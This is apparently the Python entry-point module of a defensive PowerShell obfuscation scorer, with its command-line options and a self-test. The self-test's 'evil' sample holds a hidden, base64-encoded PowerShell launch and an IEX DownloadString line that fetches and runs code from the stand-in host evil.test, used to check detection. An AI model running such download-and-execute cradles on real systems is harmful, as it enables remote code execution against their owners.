

from __future__ import annotations
from .deps import Path, argparse, os, signal, sys
from .batch import batch_scan
from .constants import VERSION, WEBSITE
from .engine import score_powershell
from .entropy import shannon_entropy
from .files import atomic_write_json, read_script, sha256_of
from .menu import main_menu
from .session import _do_analysis
from .ui import C, banner, color, err, logger, ok, show_help

# ─── ENTRY POINT ─────────────────────────────────────────────

def run_self_test() -> int:
    """Offline PowerShell obfuscation scoring self-test under /tmp.
    Distinct from ORisk USB threat scoring."""
    import tempfile, shutil as _sh
    sandbox = Path(tempfile.mkdtemp(prefix="oscorer_selftest_", dir="/tmp"))
    passed = failed = 0
    def check(name, cond):
        nonlocal passed, failed
        mark = color("[ OK ]", C.GREEN) if cond else color("[FAIL]", C.RED)
        print(f"  {mark} {name}")
        if cond: passed += 1
        else:    failed += 1
    print(color("  OScorer Self-Test  (offline / sandboxed)", C.CYAN + C.BOLD))
    print(color("  Scope: PowerShell obfuscation risk — NOT USB device scoring (ORisk)", C.DIM))
    try:
        benign = "Get-ChildItem -Path C:\\Temp | Select-Object Name,Length\nWrite-Host 'hello'"
        r_benign = score_powershell(benign)
        check(f"benign scores low ({r_benign['score']})", r_benign["score"] < 40)

        evil = (
            "powershell -nop -w hidden -enc "
            "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAVABvAGQATABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwBlAHYAaQBsAC4AdABlAHMAdAAvAHAAbwBhAGQAJwApAA==;"
            "IEX (New-Object Net.WebClient).DownloadString('http://evil.test/x');"
            "[char]105+[char]101+[char]120; `G`e`t-`P`r`o`c`e`s`s"
        )
        r_evil = score_powershell(evil)
        check(f"obfuscated scores high ({r_evil['score']})", r_evil["score"] >= 40)
        check("evil > benign", r_evil["score"] > r_benign["score"])
        check("risk_level present", r_evil["risk_level"] in ("Low", "Medium", "High", "Critical"))
        check("sha256 stable", sha256_of("abc") == sha256_of("abc") and len(sha256_of("abc")) == 64)
        check("entropy of randomish > plain", shannon_entropy("AAAA") < shannon_entropy("A7f!xQ9z"))

        out = sandbox / "score.json"
        atomic_write_json(str(out), {"benign": r_benign["score"], "evil": r_evil["score"]})
        check("sandbox JSON written", out.is_file())
    except Exception as e:
        err(f"Self-test crashed: {e}")
        failed += 1
    finally:
        try: _sh.rmtree(sandbox, ignore_errors=True)
        except Exception: pass
    if failed == 0:
        ok(f"ALL {passed} CHECKS PASSED — PS obfuscation scorer healthy.")
        return 0
    err(f"{failed} FAILED, {passed} passed.")
    return 1


def main() -> int:
    if len(sys.argv) > 1 and sys.argv[1] in ("--self-test", "-T") and not any(a.startswith("-") and a not in ("--self-test", "-T") for a in sys.argv[2:]):
        # handled below when parser sees flag; also support bare invocation
        pass
    if len(sys.argv) == 2 and sys.argv[1] in ("--self-test", "-T"):
        banner()
        return run_self_test()
    if len(sys.argv) > 1:
        parser = argparse.ArgumentParser(
            prog="OScorer",
            description="PowerShell Obfuscation Scorer — owlsec.org",
            add_help=False,
        )
        src = parser.add_mutually_exclusive_group()
        src.add_argument("-f", "--file",      metavar="FILE",
                         help="Path to a .ps1 script file")
        src.add_argument("-c", "--command",   metavar="CMD",
                         help="PowerShell command string to analyze")
        src.add_argument("--batch-dir",       metavar="DIR",
                         help="Directory to scan recursively")
        parser.add_argument("--no-report",    action="store_true",
                            help="Skip saving JSON report and alert log")
        parser.add_argument("--output-dir",   metavar="DIR",
                            help="Directory for report output files")
        parser.add_argument("--min-score",    metavar="N", type=int, default=70,
                            help="Minimum risk score to save report (default: 70)")
        parser.add_argument("-H", "--help",   action="store_true",
                            help="Show this help message")
        parser.add_argument("-v", "--version", action="version",
                            version=f"OScorer {VERSION} — {WEBSITE}")
        parser.add_argument("--no-color",     action="store_true",
                            help="Disable ANSI color output")
        parser.add_argument("--self-test",   action="store_true",
                            help="Run offline sandboxed self-test and exit")

        args = parser.parse_args()

        if args.no_color:
            # Patch color class to empty strings at runtime
            for attr in vars(C):
                if not attr.startswith("_"):
                    setattr(C, attr, "")

        output_dir = args.output_dir
        if output_dir:
            os.makedirs(output_dir, exist_ok=True)

        banner()

        if args.help:
            show_help()
            return 0

        if getattr(args, 'self_test', False):
            return run_self_test()

        if args.batch_dir:
            if not os.path.isdir(args.batch_dir):
                err(f"Directory not found: {args.batch_dir}")
                return 1
            batch_scan(
                args.batch_dir,
                no_report=args.no_report,
                output_dir=output_dir,
                min_score=args.min_score,
            )
            return 0

        if args.file:
            if not os.path.isfile(args.file):
                err(f"File not found: {args.file}")
                return 1
            content     = read_script(args.file)
            source_name = os.path.basename(args.file)
        elif args.command:
            content     = args.command
            source_name = "Direct Command"
        else:
            show_help()
            return 0

        _do_analysis(source_name, content,
                     save=not args.no_report,
                     output_dir=output_dir)
        return 0

    # Interactive menu mode
    main_menu()
    return 0


def main_guard():
    signal.signal(
        signal.SIGINT,
        lambda _s, _f: (
            print(color("\n\n  [!]", C.ORANGE) +
                  color(" Interrupted — owlsec.org  🦉\n", C.YELLOW)),
            sys.exit(0),
        ),
    )
    try:
        raise SystemExit(main())
    except KeyboardInterrupt:
        print(color("\n\n  [✔] Terminated — owlsec.org  🦉\n", C.YELLOW))
    except Exception as exc:
        logger.exception("Fatal error")
        print(color(f"\n  [✘] Fatal error: {exc}", C.RED))
        sys.exit(1)
